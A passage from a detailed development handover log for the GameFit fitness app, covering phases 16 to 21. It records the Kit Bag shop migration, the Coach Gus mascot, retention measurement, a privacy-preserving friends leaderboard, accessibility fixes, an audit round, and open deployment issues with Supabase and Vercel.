gym bag, yoga block) stands beside the athlete, **wear** (sweatband, training
cap, sport glasses, finisher medal) is fitted on them, and **finish** (chalk
cloud, finish tape, rank confetti) plays over them when a workout ends. The
owner merged options 2, 5 and 8 of the gear-shop study and chose refunds for
the old items. The nine item pictures were generated on flat green with
Seedream 5.0 Flash (via claude.ai, 13.5 credits) and keyed out locally; the
originals, cut-outs and generation record are in the owner's
`Design directions\Athletes\kitbag_items`.

- **Deploy order matters.** Migration `20261115120001_kit_bag.sql` must be
  applied (`npx supabase db push`) before the app update ships. It refunds
  every retired item at catalog price (ledger kind `refund`, never more than
  the player spent, idempotent), retires the old catalog rows, adds
  `profiles.equipped_kit` (not in the UPDATE grant), adds `kit_bag(action,
  item, slot)` as the only write path, swaps the leaderboard's
  `equipped_accessory` for `equipped_kit`, and **drops
  `purchase_accessory()`**, so the old app's shop stops working the moment the
  migration lands. Ship the app right after.
- `npm run check:kitbag-sql` runs every migration in PGlite (an embedded
  Postgres, dev dependency) with stand-ins for Supabase's auth and storage
  schemas, then checks refunds, purchase, equip, unequip and every refusal. It
  is part of `npm run verify`.
- `src/components/avatar/kitbag.js` is the catalog and the placement math.
  Its prices are display only; the server charges from `public.accessories`,
  and `tests/unit/kitbag.test.ts` fails if the two disagree.
- **Wear placement comes from measured anchors** (`anchors.json`): the face
  centre line, head top, eye line, chin and face width in each of the 40
  pictures. The relaxed pictures were measured by hand on a grid; the other
  30 come from face template matching in `scripts/measure-athlete-anchors.py`
  (Python, numpy, Pillow), with six hand corrections recorded in the script.
  Re-run it only if a cast picture changes, then check `/avatar-gallery`.
- Each anchor carries a `hide` list, because many pictures already have
  something where an item would go: hijab, visor, cap, beanie or headphones
  (head items off), hands over the head, Daniel's own elite medal, hands or a
  phone at the chest (medal off), and Yara's bun (cap off, sweatband fine).
  The shop says how many of the player's four pictures an item shows in.
- Items render inside each picture's own frame (`KitLayer` in
  `AthleteAvatar`), so they track the portrait, the bust in Home's XP ring,
  and the celebrating picture a tap swaps in. Faces carry no kit.
- `public/kitbag/` is generated by `npx tsx scripts/build-kitbag-assets.mjs
  <cutoutDir>` (nine transparent WebPs, 97 KB). Transparent pixels are set to
  the items' dark outline colour before scaling so no green can bleed back.
- `/avatar-gallery` has a Kit Bag bench: every athlete in all four pictures
  with any floor and wear item, plus the three finish effects.
## Phase 16: the coach pup (branch `feat/coach-pup`, 2026-11-15)

The owner picked mascot option 01 of the mascot study: a full-body Siberian
husky (slate and white fur, ice-blue eyes, an Ignition-orange tee) that is
the AI coach's face everywhere. It replaces three things at once: the
goggled orange husky of phase 9 in the logo and icons, the separate little
figure onboarding used to draw, and the faceless chat.

- **The rig** is `src/components/brand/CoachPup.jsx` with its data in
  `pupRig.js` (palette and 20 poses: idle, wave, cheer, clap, thumbsUp,
  fistPump, present, point, listen, think, idea, talk, worried, sad, sleep,
  stretch, reach, run, shrug, love). SVG built from JSX, no innerHTML. A
  requestAnimationFrame loop writes transforms to refs, so a pose change
  eases in and the pup breathes, blinks and wags without a React render per
  frame. It pauses off screen and in hidden tabs, and under reduced motion it
  holds the pose still.
- Props worth knowing: `variant="face"` (head only, for chat), `talking`,
  `interactive` (tap to cheer), `decorative` (aria-hidden, for when text
  beside it says everything, such as inside the splash `<h1>`), and
  `settle={ms}` (relax to idle, because a wave that never stops reads as a
  glitch). Emotes are left out of the face variant: they sit on the body
  grid and would poke out of the square crop.
- `CoachLine.jsx` is the pup plus a bubble that types the line while the
  mouth moves. The full line is laid out invisibly under the typed part, so
  the bubble never changes size, and screen readers get it whole.
  `tone="dark"` is for the screens that paint charcoal in both themes
  (onboarding, workout complete).
- **Where it appears:** splash and sign-in (wave, then settle), every
  onboarding step with its own pose (the figure stays mounted, so poses
  morph instead of popping), Home's tip card (`coachMoment(user)` in
  `src/lib/coach.js` picks pose and line from the player's numbers), the chat
  (a face beside every reply, talking for a moment on the newest one,
  thinking while a reply loads), workout complete (`completionLine`), and the
  404 page (shrug). `/avatar-gallery` benches every pose and the five
  workout-complete lines, because that screen needs a real workout.
- **The logo and icons are the pup's head.** `brand.js` draws it in the
  rig's own coordinates and places it with one transform per rig
  (`HEAD_ON_GRID`), so the mark and the moving coach are the same face.
  `shapesToSvg` and `Logo.jsx` both apply that transform. FIT keeps the
  Ignition orange through a new `BRAND.accent`; `BRAND.fur` is slate now, so
  never colour anything orange from `fur` again. Regenerated with
  `npx tsx scripts/generate-brand-assets.mjs` and `npx @capacitor/assets@3
  generate` with `#141416` on all four background flags; its usual side
  effects (manifest rewrite, stray root `icons/`, line-ending-only changes to
  AndroidManifest, the anydpi XML and the iOS Contents.json) were reverted.
- **The coach's name is one constant per runtime:** `COACH_NAME` in
  `src/lib/coach.js` (app, legal pages, route titles, llms.txt through
  `vite.config.js`) and in `supabase/functions/_shared/coach.ts` (the
  `coach-g` system prompt and limit message, the Premium welcome email).
  `tests/unit/coach.test.ts` fails if the two differ or if a listed file
  spells the name out. **The coach is Coach Gus** (owner's pick, 2026-11-15;
  it was "Coach G"). Renaming again is those two lines and a merge to
  `main`, which now redeploys the functions (see "Edge Functions deploy on
  every push to main" under Open issues). On 2026-11-15 the rename's merge did
  NOT redeploy them, and the owner deployed by hand (coach-g 37,
  stripe-webhook 34); that was before `main` held every applied migration,
  which is the likely reason. The function's
  folder name stays `coach-g`; it is an endpoint path, not something users
  see. README and docs/PROJECT_OVERVIEW use the new name; dated docs (audits,
  rollout notes) and applied migrations keep the old one as history.
- Carried over the same day: the marketing site's `Logo.astro` draws the pup
  head from the same shape data (exported from `brand.js`, not retyped), the
  site's favicons, apple-touch icon and OG image are this repo's files, and
  `store-assets/` plus the site's `public/screens/` were recaptured with the
  Home tip card. `llms.txt` now describes the athlete cast, Beginner to Elite,
  the Kit Bag and Coach Gus; `tests/seo.spec.js` checks for "2D pictures"
  and for no "3D" instead of the old "2D SVG" avatar claim.

## Phase 17: retention measurement (merged 2026-11-15)

**Live since 2026-11-15.** The migration
`20261111130001_retention_measurement.sql` was already applied to the live
database, and the app code merged to `main` on 2026-11-15, so app opens are
recorded from that day. Opens before it were never recorded and cannot be
recovered. The merge came from `feat/retention-measurement-r2`, a second
rebase onto `main` after the coach pup landed; PR #8 was closed, not merged,
and its GitHub branch is the older copy. `docs/RETENTION_MEASUREMENT.md` holds
the owner steps and is the methods reference for the book chapter:
definitions, formulas with a worked example, and limits.

**The merge was the whole release.** It shipped the frontend that reports app
opens and put the migration file into `main`, so `npx supabase db push` runs
from `main` again (see "Exact next steps"). No table and no Edge Function
changed.

**Owner steps still open:** the permission check, flagging the QA account,
and confirming that opens arrive (steps 2, 3 and 5 in the document). Flagging
after the merge is safe: `retention_scope()` applies `analytics_excluded_users`
when the figures are computed, not when an open is recorded, so a flagged
account drops out of every figure, including the tracking start date.

The paper claims to enhance retention and nothing measured it. This adds the
measurement from the database alone, with no third-party service.

**An active day** is an Asia/Dubai calendar day on which the server recorded a
logged workout (`workouts.created_at`), an accepted coach request
(`ai_request_logs.created_at`), or an app open (`activity_days`, new). Workouts
and coach requests are read from their own tables, never copied, so history
goes back to the first signup. Meal logs are excluded because the client can
write that table's timestamps.

What was added:

- `supabase/migrations/20261111130001_retention_measurement.sql`:
  `activity_days` (user, Dubai date, source; no time of day), the zero-argument
  `record_app_open()` RPC, `analytics_excluded_users`, and four service-role
  reporting functions: `retention_cohorts`, `retention_active_days`,
  `retention_weekly_engagement`, `retention_report`.
- `src/lib/activityDay.js` (the rule, import-free so Node can test it) and
  `src/lib/appOpen.js` (the wiring), started from `main.jsx`.
- `scripts/export-retention.mjs` and `npm run export:retention`.
- 80 tests in four files under `tests/unit/` (109 with the adaptation, athlete
  and Kit Bag tests). `npm run test:unit` names its files one by one, so a new
  test file runs only after it is added to that script.
- `tests/app-open.spec.js`: the one browser test of the wiring. It signs in
  with every Supabase call stubbed and is Chromium-only for the same reason
  as the OTP test (WebKit does not honour cross-origin stubs).
- A privacy page paragraph and list item for the new data.

Things that are easy to get wrong:

1. **Never rename or edit the migration file.** It is applied, and the live
   history records it by version number. A change to the retention functions
   is a new migration.
2. **`app_open` history starts on the day this branch's frontend goes live**,
   which is later than the day the migration was applied. For a cohort that
   signed up earlier, the `any` definition understates its early days. Use
   `core` or `workout` for those, and read `app_open_tracked`.
3. **Unbounded retention is meaningless without its as-of day.** It can only
   rise as time passes. Accounts that have not reached day N are in neither
   the numerator nor the denominator (`eligible`), and a rate with nobody
   eligible is null, not zero.
4. **Supabase grants every new `public` function to `anon` and
   `authenticated`.** Each function in the migration revokes explicitly, and
   `tests/unit/retention-access.test.mjs` reads the grants from the catalog.
   A new `retention_*` function fails that test until it is listed there.
5. **The unit tests run the real migration files** in PGlite, the same
   package and version (0.2.17) that `npm run check:kitbag-sql` uses, so they
   also prove the whole migration chain applies to an empty database. That
   PGlite is Postgres 16.4 and production is 17.6; keep the SQL to features
   both have. `check:kitbag-sql` applies this migration as well.
6. **The export script does no arithmetic.** Every figure comes from
   `retention_report()`. Keep it that way, or a number in the paper stops
   tracing to one SQL function. The service role key comes from the
   environment only and is never printed.
7. **Exports do not live in this repository.** The owner keeps them in the
   book chapter's working folder, in a `Retention data` subfolder, passed with
   `--out`. Do not write that personal path into any tracked file.
8. **Flag the QA account** in `analytics_excluded_users` (see the document). The authed end-to-end journeys sign in with it and will
   record an app open. Accounts with `role = 'admin'` are excluded
   automatically.

How this sits with what landed first (rebased onto `main` at `3f88ecd` on
2026-11-15, after Phases 13, 14 and 15):

- Three migrations are newer than `20260815120001`: coach feedback
  (`20261111120001`), this one (`20261111130001`), and the Kit Bag
  (`20261115120001`). `main`'s notes record all three as applied, so a push
  from this branch has nothing to apply.
- This branch adds no dependency. It uses the PGlite that came in with the
  Kit Bag.
- `feat/vercel-analytics` (PR #4, still open) sets the privacy page date to
  26 September 2026; keep the later date.

What this does not show: that gamification improves retention. The figures
describe behaviour. The claim needs a comparison (a control condition or a
benchmark under the same definition), and the system has neither.

Found in passing, fixed on 2026-11-15 (branch `fix/coach-credits`). The note
written here said the counter used the UTC month and the server the Dubai
month. Reading the code showed both used UTC: the server built `month_key`
from `getFullYear()`/`getMonth()`, which read the runtime's time zone (UTC on
Supabase), so the two agreed only because of a server setting, and the free
month turned four hours after every other Dubai-day count in the app. Both
now take the Dubai month from one definition each side
(`supabase/functions/_shared/calendar.ts`, `dubaiMonth` in
`src/lib/activityDay.js`), and `tests/unit/calendar.test.ts` checks they agree
for every hour of 2026 and 2027. The same branch refunds the credit when a meal
photo analysis returns unusable JSON (422), and stops the plan button counting a
credit for a request the server refused or refunded. Merged as `8f909b5`; the
push redeployed `coach-g` as version 39, and its downloaded source contains the
fix (`calendar.ts`, the third `refundCredit()`, no `getMonth()`).

## Phase 18: friends leaderboard (branch `feat/friends-leaderboard`, 2026-11-28; merged to `main` in `520dea2`; whether the migration is applied on the hosted project is not recorded here)

The leaderboard page has two tabs, Global and Friends, and a period switch
(All-Time, This Week) that applies to either. On Friends a player invites
someone by the email address that person registered with; the friend accepts
or declines; after acceptance both see each other on a private board. The old
Friends tab was a Premium-locked "coming soon" placeholder. The lock is gone:
the database functions do not check the account type, so a lock in the page
alone would have been decoration. Making it a Premium feature again is a
product decision and would need the check inside the functions.

**Release order: apply the migration first, then merge.**
`supabase/migrations/20261128120001_friends_leaderboard.sql` goes up with
`npx supabase db push` before the branch reaches `main`. The Friends tab has
no fallback when the functions are missing, and merging to `main` deploys the
frontend at once. The Supabase GitHub integration probably applies a merged
migration by itself (see "Open issues"), but that is not confirmed and it
would land at the same moment as the frontend, so dry-run it
(`npx supabase db push --dry-run`) and apply it by hand first. The migration
also replaces `get_leaderboard()`; the new version returns the same eight
fields, so the frontend already live keeps working between the two steps.

Three tables, none readable or writable by a client (RLS on, no policies,
every privilege revoked from `anon` and `authenticated`):

- `friend_invites`: one row per invite. `invitee_email` is what the inviter
  typed; `invitee_id` is the account it can be delivered to, or NULL.
- `friendships`: one row per accepted pair, smaller id first.
- `friend_invite_usage`: invite attempts per player per Dubai day.

Six functions, all `SECURITY DEFINER` with a pinned `search_path`, all taking
the caller from `auth.uid()`: `invite_friend(email)`,
`respond_to_friend_invite(id, accept)`, `cancel_friend_invite(id)`,
`remove_friend(user_id)`, `get_friend_invites()`,
`get_friends_leaderboard(scope)`. Two helpers no client can call,
`leaderboard_display_name()` and `leaderboard_avatar()`, decide what any board
says about a player; `get_leaderboard()` now uses them too.

Five things that are easy to break:

1. **An invite must not reveal whether an address is registered.**
   `invite_friend()` returns `{"ok": true}` and stores the same kind of row
   either way. An invite that cannot be delivered is a dead letter
   (`invitee_id` NULL) that only the inviter sees, as the address they typed.
   A decline, a deleted invitee account, an invite to someone who is already
   a friend and the leftover half of two crossed invites all become the same
   dead letter instead of disappearing, because a row that vanishes from the
   inviter's list says "that address had an account". The only event that
   confirms an address is the friend accepting. This is why `invitee_id` is
   `ON DELETE SET NULL` and not `CASCADE`, and why the tables have no SELECT
   policy at all: a readable `invitee_id` is the leak.
2. **The page says one sentence after every invite**
   (`INVITE_SENT_MESSAGE` in `src/components/gamefit/FriendsPanel.jsx`). Do
   not add a second wording for any server outcome.
3. **Only confirmed accounts receive invites** (`email_confirmed_at is not
   null`), so signing up with someone else's address does not collect the
   invites meant for them. The match is case-insensitive.
4. **Limits are in the database**: 20 attempts a day (counted in
   `friend_invite_usage`, so cancelling does not hand them back), 20 pending
   invites, 100 friends, 254 characters, 30 days until an invite lapses.
5. **Both boards return the same eight fields**, and a test compares the key
   sets. The display name is first name plus last initial, at most 23
   characters, also when it has to be built from `full_name` (the old fallback
   returned `full_name` whole). `avatar_config` is cut to the six keys that
   decide which athlete is drawn (`version`, `class`, `body`, `athlete`, and
   `gender`/`outfit` for configs from the Base44 era).

Account deletion needs no change: `delete-account` deletes the auth user, and
the foreign keys remove the player's sent invites, friendships and usage rows.
Invites the player had received keep only the address the inviter typed, and
lapse within 30 days.

Tests: `tests/unit/friends-sql.test.mjs` (61 tests, part of
`npm run test:unit`) runs the migration in PGlite and attempts each claim
above as the role in question. `tests/friends.spec.js` (9 tests) covers the
page: three signed out in both browsers, six signed in against a stubbed
Supabase in Chromium only, as `app-open.spec.js` does. The PGlite harness
gained `email_confirmed_at` and `created_at` on its stand-in `auth.users`.
`scripts/check-kit-bag-sql.mjs` now applies only the migrations older than the
Kit Bag, so a later migration cannot be applied underneath it.

Not done, on purpose: no block list (a declined or removed person can be
invited again, within the daily limit), no notification or email when an
invite arrives, and no index on `lower(auth.users.email)`, so each invite is
one scan of the users table. None of it has run against the hosted project.

## Phase 19: accessibility fixes, stale streak, nav highlight (branch `fix/a11y-and-streak`, 2026-11-29; merged to `main` in `d1de16b`)

Fixes everything axe-core 4.14.1 reported on the release `520dea2` (14 views,
both themes, 390x844; method and raw output in the chapter folder's
`_build/chapter_inputs/raw/axe_520dea2/` and `axe_after_fix/`). No rule was
disabled and nothing was hidden. Frontend only, no migration.

Things to keep:

1. **Tier colours are fills; tier names use `text`.** `TIER_CONFIG[t].text`
   (and `getRank().text`) is `var(--gf-tier-N-text)`, defined per theme in
   `src/index.css`. The fills as text were 1.77 to 3.41:1 on the light
   theme's white. `npm run check:avatar` reads those variables and the grounds
   from `index.css` and fails under 4.5:1 on page, surface, elevated, a tier
   chip and a tier-tinted card. Exception: a screen that paints a literal
   charcoal ground in both themes (workout complete) uses `color`.
2. **`--gf-error` / `--gf-success` / `--gf-on-error`**, not the dark theme's
   literals `#E5614A` / `#5FBF7C`, for text on themed grounds. The literals
   left in screens this scan did not reach (Nutrition tab, Premium modal,
   Avatar Coach, Admin) were replaced in Phase 21.
3. **One `<main>` per screen, `BottomNav` outside it** (a fixed element inside
   the transformed `ScreenTransition` is positioned against it). One `h1` per
   screen; Home's is the greeting.
4. **`XPRing`'s progressbar role is on the SVG**, not the wrapper: the wrapper
   holds the tappable avatar, and a progressbar may not contain a button.
5. **Do not fade text to show "locked".** The Coach Premium plans and the
   Avatar rank path were drawn at 60% and 45% opacity (2.2 to 3.2:1); they now
   use a dashed edge and a lock, and only the emblem fades.
6. **The streak shown is `liveStreak()`** (`src/lib/activityDay.js`).
   `profiles.current_streak` is only rewritten by the next `log_workout()`, so
   a streak that lapsed months ago still read "1 day" and the coach said it
   "ends at midnight". The display applies the server's own rule on the Dubai
   calendar from `last_workout_day`: alive while the last workout was today or
   yesterday in Dubai, else 0. Re-checked when the app returns to the
   foreground. No database change was needed.
7. **The active tab follows the URL** (`src/lib/tabRoutes.js`, read in
   `TabStackNavigation.jsx`). Non-tab routes (leaderboard, Premium) keep the
   tab you came from; opened directly, Home. The active button carries
   `aria-current="page"`.

The measurement scripts select the progress card by an `h3` reading
"Last 14 Days" and the Avatar Shop control as a button named "Shop", so those
stay as they are. The scan depends on them.

## Known limitations (disclosed, not hidden)

- **The adaptive coach loop is deployed but not checked live.** Step 4 of
  phase 13 (a "Too Hard" rating, then one row in `coach_feedback`) is the
  owner's to run.
- **iOS builds need a Mac** — user is on Windows. `docs/STORE_SUBMISSION.md`
  recommends Codemagic's free tier (cloud Mac builds from the GitHub repo).
- **Captcha: the client half is built, the dashboard toggle is the last step.**
  Cloudflare Turnstile is wired into every form that hits a captcha-gated auth
  endpoint (see the phase 8 section). Enabling it is a Supabase dashboard
  setting (Auth → Attack Protection); `config.toml` in this repo is a local-dev
  template and pushing it would wipe hosted auth settings. **Deploy the
  frontend before saving that setting** — enforcement begins the instant it is
  saved, with no grace period, so saving first breaks every login on the live
  site. Verify which state production is in by attempting a login with junk
  credentials: `invalid_credentials` means off, `captcha protection: request
  disallowed` means on.
- **"Prevent use of leaked passwords" is still disabled** (same dashboard page).
  One toggle; checks new passwords against the HaveIBeenPwned corpus.
- **No real-device QA yet** — only Playwright (real browser engine) and
  DOM-level automated checks have run. The in-app browser-pane testing tool
  used for most of this session **freezes `requestAnimationFrame` on hidden
  tabs**, so Framer Motion onboarding transitions and the workout timer
  screen could not be visually verified there; worked around with headless
  rendering (avatars) and Playwright (store screenshots), but a real-phone
  walkthrough is still outstanding.
- Legal pages are drafts, not lawyer-reviewed.
- Engagement emails not scheduled; marketplace is a placeholder; the friends
  leaderboard is built on a branch and waits for its migration (phase 18),
  with no block list and no invite notification; the drawn SVG rig (dev gallery only
  since phase 14) has a known shoulder-seam artifact at large render sizes;
  QA test account needs cleanup before public launch.

## Open issues / things to watch

- **Edge Functions deploy on every push to main (observed 2026-11-15).**
  Pushing `8f909b5` redeployed `coach-g`, `create-checkout`, `strava-auth` and
  `stripe-webhook` about 40 seconds later, all with one timestamp
  (19:27:23 UTC); the push of `a53aadf` before it did the same. Those are the
  four functions listed in `supabase/config.toml`; `delete-account`, which is
  not listed there, stayed at version 2. This is the Supabase GitHub
  integration (the 2026-11-11 notes saw the same thing). Earlier on
  2026-11-15 a merge that changed `coach-g` did not redeploy it. The likely
  cause, not confirmed in the dashboard: until `a53aadf`, `main` lacked an
  applied migration, and the integration applies migrations before functions,
  so its run failed at the migration step. Consequences: a function change
  goes live with the merge, and a migration merged to `main` probably does too,
  so dry-run every migration before merging it. To check what is live, use
  `npx supabase functions list` (versions) and `npx supabase functions
  download <name> --workdir <scratch folder>` (source); download writes into
  `<workdir>/supabase/functions`, so never point it at a checkout, and copy
  `supabase/.temp/project-ref` into the scratch folder first.

- **Regenerating the marketing site's screenshots is now one command**
  (resolved 2026-08-14). `gamefit-web/scripts/capture-screens.mjs` logs in
  with the QA account against a running app dev server and writes
  `public/screens/*-420.webp` and `-840.webp`. Run it whenever the app's
  design changes, or the site silently goes stale — which is exactly what
  happened after the palette swap. `scripts/store-screenshots.mjs` in this
  repo does the same job for `store-assets/`.

- **`.claude/` broke `npm run lint` and now has a global ignore.** ~269 agent
  skills are installed there, and ESLint's flat config was linting their JS.
  `eslint.config.js` gained an `ignores` block covering `.claude/`, `dist/`,
  `android/`, `ios/`, `store-assets/`, `scratchpad/`. If lint starts failing
  on a file nobody wrote, check that list first.


- **Supabase was restored by the owner on 2026-08-08** — the project is
  Healthy again (eu-central-1 Frankfurt, nano compute). It had auto-paused
  after ~1 week idle on the free tier. Login and the QA account both work;
  the store-screenshot script ran against it successfully. Recurrence is
  still unprevented — Supabase Pro or a weekly keep-alive ping (e.g. a
  GitHub Actions cron hitting a REST endpoint) remains an open owner
  decision.

- **⚠️ The live app is behind Vercel's Security Checkpoint (found
  2026-08-08)** — a plain Playwright visit to
  `gamefit-app.vercel.app/login` gets a bot-detection challenge page with
  no form on it, so `scripts/store-screenshots.mjs` cannot log in against
  production. Run it against `http://localhost:5173` instead (it takes a
  base URL argument). Worth checking whether Attack Challenge Mode is
  deliberately on in the Vercel project, since it also affects anything
  else automating against production.

- **Edge cache can make a deploy look like it failed** — after pushing,
  `gamefit-app.vercel.app` served `X-Vercel-Cache: HIT` with an age of
  hours, so the bundle hash looked unchanged. Query-string busting did not
  defeat it. Check the deployment-specific URL or the Vercel dashboard
  rather than concluding a deploy did not land.

  **2026-08-14 update — this bites harder than it looks, and the deployment
  URL is not the escape hatch.** Verifying the phase 6 push, the alias served
  cached HTML pointing at a bundle that no longer existed, so the asset request
  fell through the SPA rewrite and returned 2879 bytes of *HTML* with
  `Content-Type: text/html`. Grepping that for palette values gives zero hits
  for both the new and the old ones, which reads exactly like a failed deploy.
  Always check `Content-Type` and byte count before believing a content grep.
  Deployment-specific URLs (`gamefit-<hash>-game-fit.vercel.app`) are behind
  **Vercel SSO** and 302 to `vercel.com/sso-api`, so they cannot be curled.

  What works, in order: `gh api repos/muhammet-tm/<repo>/deployments` then
  `/deployments/<id>/statuses` gives the real build state and SHA without any
  Vercel auth. Then re-request the alias until `X-Vercel-Cache: MISS`, and only
  then compare content.

- **RESOLVED 2026-08-14: the marketing site's deploy was landing all along.**
  The previous checkpoint recorded "the site's Vercel deploy is not landing" as
  an unresolved blocker, on the evidence of `X-Vercel-Cache: HIT` with a
  climbing `Age`. That was the cache trap above, not a broken deploy. Verified:
  every recent site deployment reports `state: success` via the GitHub API, and
  the live CSS bundle filename matches a fresh local build exactly
  (`BaseLayout.EE7qYyXt.css` — Astro content-hashes, so an identical name is
  identical content). The regenerated `public/screens/*.webp` also match live
  byte-for-byte. **Do not spend time re-diagnosing this.** Compare content or
  content-hashed filenames; cache headers say nothing about what was deployed.

- `scripts/render-avatars.mjs` was modified outside this session (currently
  in good, working state per the file listing above) — if avatar art work
  resumes, read it fresh rather than assuming the version described in old
  history.
- Two odd untracked items sitting in the repo root, **not created by this
  session's work and not investigated** — flag to the user if they come up:
  `CLAUDE.MD.md` (empty, 0 bytes) and `gamefit-app/` (looks like an Obsidian
  vault — `.obsidian/`, `Welcome.md`, `.base` files). Likely artifacts of
  opening this folder in Obsidian, unrelated to the codebase. Left untouched.

## Phase 20: the audit round of 2026-11-29 (branch `fix/audit-round-2026-11-29`; merged to `main` in `d1de16b`; whether its two migrations are applied on the hosted project is not recorded here)

Four audits of the release `520dea2` (code, DevOps, overall, research; in the
chapter folder's `_build/audit_2026-11-29/`) found where the app did not yet
do what the accepted abstract says, and what a reviewer cloning the repository
would trip over. This branch fixes 17 items. Built alongside
`fix/a11y-and-streak` (Phase 19), which owns accessibility, the streak display
and the nav highlight; the two touch a few of the same files in different
places, and `package.json`'s `test:unit` line, which both extend (keep both
lists when merging).

**Release order (owner steps):**

1. Apply `20261130120002_stripe_webhook_events.sql` **before** the merge. The
   merge redeploys `stripe-webhook`, which now writes only through
   `apply_stripe_event()`. If the function is missing, every Stripe event gets
   a 500 and Stripe retries for up to three days, so nothing is lost, but
   nothing is applied either.
2. `20261130120001_keep_record_badges.sql` is order-independent (same result
   shape before and after).
3. Dry-run first (`npx supabase db push --dry-run` must list exactly these two
   files), then push, then merge. The GitHub integration may apply merged
   migrations itself (unconfirmed); applying by hand first keeps that harmless.
4. After the merge the integration redeploys five functions, not four:
   `delete-account` is now in `config.toml` (`verify_jwt = true`).
5. Optional Vercel variables: `VITE_AUTH_OTP_LENGTH=8` (the hosted code
   length; unset, the field takes 6 to 10 digits) and, at the DNS cutover,
   `VITE_SITE_URL=https://gamefit.online`.
6. Optional repository secrets for the keep-alive: `SUPABASE_URL` and
   `SUPABASE_ANON_KEY`. Without them the workflow prints a notice and passes.

**The adaptation rule now reads the workout record** (abstract: "adapts
through the user's difficulty ratings and recent workouts"). First match wins;
"regular" means at least 2 sessions in 14 days, the latest under 10 days ago:

| Ratings (3 newest, 30 days) | Workouts (14 days) | Decision |
|---|---|---|
| latest too hard, or 2 of 3 | any | ease |
| latest too easy, none too hard | regular | progress |
| latest too easy, none too hard | not regular | hold, and the line says why |
| latest too easy, one too hard | any | hold (mixed) |
| latest just right | any | keep |
| none | none | no block at all |
| none | 1 or more, the latest 10+ days ago | ease (return after a break) |
| none | 1, recent | hold |
| none | regular | none |

Thresholds and their reasons are constants in `adaptation.ts`
(`MIN_SESSIONS_TO_PROGRESS`, `RETURN_GAP_DAYS`). The record never overrides a
"too hard" and never progresses on its own. Known limit: 14 days of workouts
cannot tell a new account from one idle for longer. Eval Part A changed in two
states (`low-activity-no-ratings` none to ease; `low-activity-too-easy`
progress to hold), recorded in `eval/adaptability/rubric.md`; the judge's
rubric section is unchanged. Of the 60 original recorded scenarios, one
request changed (`plan: ratings progress, no workouts`, now hold).

**Other coach changes** (`_shared/`, recording re-made at `84fd697`):

- `sanitize.ts` keeps letters, marks and digits of every script. Arabic and
  Russian injuries, allergies and goals now reach the model; before, an
  Arabic injury note arrived as "none stated". An injury note the sanitizer
  empties (emoji only) still counts as an injury, and "no" in Russian, Arabic
  and Turkmen is no injury (`injury.ts`). Region recognition is still English
  for the prompt (the screen reads Arabic, Russian and Turkmen since Phase 22).
  **Never write `\uXXXX` escapes through the editing tool**: in this session
  it decoded them into literal characters (a U+2028 inside a regex broke a
  test file). Use `\u{...}`, code points, or a script.
- The chat window drops coach turns at both ends, so a request always opens
  and closes with the user (from the 11th question it opened with the coach).
- `meal_name` is screened like `notes` (reward claims, an intake under the
  floor, links, markup), without the under-18 advice screens.
- `helpers.ts` pins `npm:@supabase/supabase-js@2.110.0` (package-lock's
  version); `tests/unit/edge-pins.test.mjs` fails if they drift.

**Stripe webhook:** one call, `apply_stripe_event(event_id, type, created,
customer, subscription, user_id)`, in one transaction under a per-customer
advisory lock: `duplicate` (event id seen), `stale` (older than the newest
applied Premium-changing event of the customer; same second is not stale),
`ignored` (nobody to apply it to, or an old subscription ending), `applied`.
A failed call answers 500 so Stripe retries. Emails go out only for
`applied`, and the welcome email now states the real limits (100 requests a
day, 30 photos) instead of "unlimited".

**App changes:**

- Nutrition tab: a "Plan a day of meals" card sends `type: 'nutrition'`
  (preference, allergies in any language) and renders the answer with the
  server's disclaimer. No rating on it, on purpose: ratings steer the
  training load.
- Meal photo: re-encoded on a canvas before upload (`src/lib/mealPhoto.js`):
  no EXIF, GPS or camera name, at most 1,600 px, named `<epoch ms>.jpg`
  (never the original file name). A photo that cannot be decoded is not
  uploaded. The estimate sheet is now editable (name, type, calories,
  macros, checked by `mealEntrySchema`), saving costs no second analysis, and
  every failure shows a sentence (the server's own where there is one).
- Error boundaries: around every coach answer (falls back to plain text) and
  at the app root (a recovery message). The chart title that threw is fixed.
- Invented figures: "Weight Lifted" (900 kg per strength workout) became
  "Strength Sessions"; calories burned say "Est."; the admin page carries a
  "Sample data" banner; the unused mock coach replies are gone.
  `get_monthly_stats` still computes `totalWeightLifted` in SQL; nothing shows
  it. Dropping it needs a migration applied after the frontend, because the
  old frontend reads the key.
- Sign-up code: one labelled numeric field (`src/lib/otp.js`), 6 to 10
  digits, Arabic-Indic and full-width digits accepted.
- Legal pages take the deletion address from `VITE_SITE_URL`
  (`src/lib/site.js`, shared with `vite.config.js`); the store answers point
  at the Vercel alias until the cutover. Contact emails still say
  `support@gamefit.online` (owner decision).

**Repository:** `.nvmrc` (22) and `engines` (22.x; Vercel reads it, so the
production build now uses Node 22 like CI); CI has `permissions: contents:
read`, SHA-pinned actions, `node-version-file`, full history on the verify job
(the two fixture provenance tests now run in CI) and the Kit Bag SQL check;
`.github/workflows/keep-alive.yml` (every three days, `permissions: {}`, one
curl, no action); `scripts/measure/` holds the chapter's first-load,
Lighthouse and axe scripts (credentials from the environment only);
`README.md` documents the dummy-backend e2e run.

**New tests:** `economy-sql.test.mjs` (log_workout arithmetic, streak and
level bonuses, both daily caps, every protected profile column refused, own-row
reads, the AI credit cap, badges, `pg_temp` on every SECURITY DEFINER),
`stripe-webhook.test.ts`, `audit-round.test.ts`, `client-audit.test.ts`,
`edge-pins.test.mjs`, `workflows.test.mjs`, and `tests/audit-round.spec.js`
(signed-out in both browsers; stubbed signed-in journeys in Chromium).

**Not done here, owner decisions:** a LICENSE (none exists; choosing one is
the owner's call); real counts on the admin page need an admin-only SQL
function. (The Premium copy that promised coaching with no limit was fixed in
Phase 21.)

## Phase 21: release candidate `release/2026-11-30` (#13 then #12, plus accessibility and copy; merged to `main` as `d1de16b`, #14)

`release/2026-11-30` is `origin/main` (520dea2) with `fix/audit-round-2026-11-29`
(PR #13) and then `fix/a11y-and-streak` (PR #12) merged `--no-ff`. The only
conflict was `package.json`'s `test:unit` line, which both extend: both lists
are kept. Release order is Phase 20's (apply
`20261130120002_stripe_webhook_events.sql` and
`20261130120001_keep_record_badges.sql` after a dry run, then merge).

**Accessibility on the screens the first scan did not reach.**
`scripts/measure/axe-scan.cjs` now scans the chapter's 14 views first and
unchanged (`AXE_ONLY_CHAPTER_VIEWS=1` stops there), then 34 more screens per
theme: Coach chat, the Nutrition tab (free and Premium, Add Meal sheet and
its meal-type picker, one-day meal plan, editable meal estimate), the Premium page (free and
Premium) and sheet, Avatar Coach, the Friends invite states, Monthly Summary,
Marketplace, all ten onboarding steps, the five admin tabs and the New Reward
